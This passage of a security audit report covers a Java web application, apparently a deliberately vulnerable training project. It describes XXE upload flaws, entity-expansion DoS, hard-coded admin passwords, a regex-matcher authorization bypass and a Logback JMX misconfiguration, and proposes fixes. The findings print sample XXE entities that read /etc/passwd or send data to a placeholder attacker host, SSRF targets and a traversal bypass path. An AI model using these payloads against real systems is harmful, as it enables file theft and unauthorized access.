- **CWE**: CWE-611
- **Evidence**:
```java
    @PostMapping("/readxlsx")
    @ResponseBody
    public String ooxml_xxe(MultipartFile file) throws IOException {
        XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an arbitrary user-supplied file and hands its raw `InputStream` directly to `XSSFWorkbook`, which parses the OOXML package's internal XML parts (`[Content_Types].xml`, `xl/sharedStrings.xml`, `xl/worksheets/*.xml`) with the default (entity-resolving) document factory used by POI versions <= 3.14. An attacker uploads a crafted `.xlsx`/`.xml` file containing an external entity declaration such as `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or `<!ENTITY xxe SYSTEM "http://attacker/?d=">`; POI resolves the entity during parsing. Because the endpoint reflects every parsed cell value back in the HTTP response (`return sbResult.toString();`), this becomes a fully in-band XXE: the attacker reads local files from the server (`file:///etc/passwd`, `WEB-INF/web.xml`, application properties with DB credentials), performs internal network requests (SSRF against cloud metadata `169.254.169.254`, internal admin services) and can exfiltrate data blind via an out-of-band DTD reference. Note the class comment itself confirms the affected library range ("3.10 or below exist xxe vuln").

### [MEDIUM] Unbounded XML entity expansion / unvalidated file upload leading to DoS
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:45`
- **CWE**: CWE-776
- **Evidence**:
```java
    public String ooxml_xxe(MultipartFile file) throws IOException {
        XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: No size, MIME/extension, or content validation is performed before parsing, and no XML parser hardening (disallowing DTDs / `XMLConstants.FEATURE_SECURE_PROCESSING`, entity limits) is applied. An attacker can submit a tiny OOXML file containing billion-laughs style nested entities or a highly nested/recursive XML structure; the server consumes all CPU and heap while resolving/expanding it, and the resulting huge `StringBuilder` is then materialized into the HTTP response. A single unauthenticated POST request therefore exhausts memory and makes the application unavailable (the class comment also notes POI <= 3.14 is affected by a DoS flaw).

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE in xlsx-streamer file parsing (CWE-611)

- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
    @PostMapping("/readxlsx")
    public void xllx_streamer_xxe(MultipartFile file) throws IOException {
        StreamingReader.builder().open(file.getInputStream());
    }
```
- **Explanation**: `StreamingReader.builder().open(...)` (xlsx-streamer < 2.1.0) parses the XLSX parts — notably `xl/workbook.xml` and the shared-string/sheet XML — with a default `SAXParserFactory`/`XMLReader` that still allows DTDs and external entity resolution (no `disallow-doctype-decl` / `FEATURE_SECURE_PROCESSING` hardening). The endpoint accepts an arbitrary, unauthenticated `MultipartFile` upload from any client and feeds the attacker-supplied stream straight into that parser. An attacker crafts an `.xlsx` (a zip) whose `xl/workbook.xml` contains an external entity such as:

```xml
<!DOCTYPE Workbook [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<workbook ...>&xxe;</workbook>
```

and submits it to `POST /xlsx-streamer/readxlsx`. The parser resolves the entity, giving the attacker local file disclosure (`file://`), internal network probing/SSRF (`http://169.254.169.254/...` for cloud metadata), and in configurations with entity expansion, Denial of Service via billion-laughs/entity-expansion amplification. Even though the response is `void`, the resulting error messages/behaviour or out-of-band DTD exfiltration channels make data extraction practical. The fix is to upgrade `com.monitorjbl.xlsx:xlsx-streamer` to 2.1.0 or above (which disables DTD/external entity processing) and/or reject files containing DOCTYPE declarations before parsing.

### [LOW] Unrestricted/unvalidated multipart upload endpoint (CWE-434)

- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:35`
- **CWE**: CWE-434
- **Evidence**:
```java
    public void xllx_streamer_xxe(MultipartFile file) throws IOException {
        StreamingReader.builder().open(file.getInputStream());
    }
```
- **Explanation**: The handler trusts the uploaded file entirely: there is no content-type/extension allow-list, no size limit, no authentication or authorization check, and no rate limiting before the attacker-controlled bytes are handed to the XML/ZIP parser. This lets any remote caller push arbitrarily large or malformed archives to the parser (memory/CPU exhaustion, and it delivers the payload required for the XXE above). Adding authentication plus a strict allow-list and size cap on the upload mitigates the abuse surface.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hard-coded credentials for application users (plaintext, weak passwords)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:110`
- **CWE**: CWE-798
- **Evidence**:
```java
    @Autowired
    public void configureGlobal(AuthenticationManagerBuilder auth) throws Exception {
        auth
                .inMemoryAuthentication()
                .withUser("joychou").password("joychou123").roles("USER").and()
                .withUser("admin").password("admin123").roles("USER", "ADMIN");
    }
```
- **Explanation**: The application's entire authentication realm (including the privileged `ADMIN` account) is defined in source code with fixed, weak, dictionary-guessable passwords (`joychou123`, `admin123`). Anyone with read access to the repository, build artifacts, decompiled JAR, or a leaked source dump can immediately authenticate as `admin` via the exposed `/login` form and gain administrative privileges — no exploit chain needed. Because no `PasswordEncoder` is registered, passwords are also handled in cleartext (noop-style), so the same credential pair works everywhere the config is copied. Credentials must come from an external secret store/DB and be hashed with a strong adaptive encoder (BCrypt/Argon2).

### [MEDIUM] Authorization rule uses RegexRequestMatcher (CVE-2022-22978 bypass)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```java
                .antMatchers(noNeedLoginUrl).permitAll() // no need to login page
                // CVE-2022-22978漏洞代码
                .regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
                .anyRequest().authenticated().and() // any request authenticated except above static resources
```
- **Explanation**: `regexMatchers()` matches against the raw, un-normalized request URI as presented to the filter, while the servlet container / Spring MVC later dispatches on the normalized, decoded path. An attacker can therefore prefix a non-matching segment with a traversal sequence — e.g. `GET /anything/../black_path/...` (or equivalent encoded variants) — so the regex rule does not match and the request falls through to the weaker `.anyRequest().authenticated()` rule instead of being denied, yet is still routed to the `/black_path/**` handler after normalization. The `denyAll` intent (deny for everyone, including the `admin` role) is bypassed, exposing resources that were meant to be completely forbidden. Additionally, because `.antMatchers(noNeedLoginUrl).permitAll()` is evaluated first, any overlap between the configured "no need to login" patterns and this rule silently re-opens the path to unauthenticated users. Use `antMatchers()`/`mvcMatchers()` (or a single `PathPatternRequestMatcher`) with properly anchored patterns for authorization decisions.

## src/main/resources/logback-online.xml

### [LOW] Insecure Configuration — Remote Log Reconfiguration Enabled via `<jmxConfigurator/>`
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-16 (Configuration) / CWE-284 (Improper Access Control)
- **Evidence**:
```
    <jmxConfigurator/>
```
- **Explanation**: The `jmxConfigurator` element registers the Logback `ConfigurationListener`/`JMXConfigurator` MBean, which exposes live management operations (`setLevel`, `reloadByURL`, `reset`/`start` of appenders) over JMX. If the application is started with a JMX agent that is reachable by an attacker — remote/JMX-over-RMI, an unauthenticated local JMX connector, or any process on the same host/container in a shared JMX-enabled environment — the attacker can:
  - Silently raise/lower log levels (`setLevel`) to suppress audit or security-relevant log output, hindering detection and forensics.
  - Re-point or add appenders, which can be used to write attacker-influenced data to arbitrary paths the JVM process can write to, or to exfiltrate log content, since appender classes/params are instantiated from the JMX-supplied configuration.
  - Trigger repeated reloads to degrade availability (resource exhaustion / log flooding).

  Logback/JMX exposure is a well-known attack vector (it is also the classic path for gadget-style RCE when other classes are on the classpath). The fix is to remove `<jmxConfigurator/>` unless remote log management is genuinely required, and if kept, ensure JMX is bound to localhost with authentication and SSL enabled.
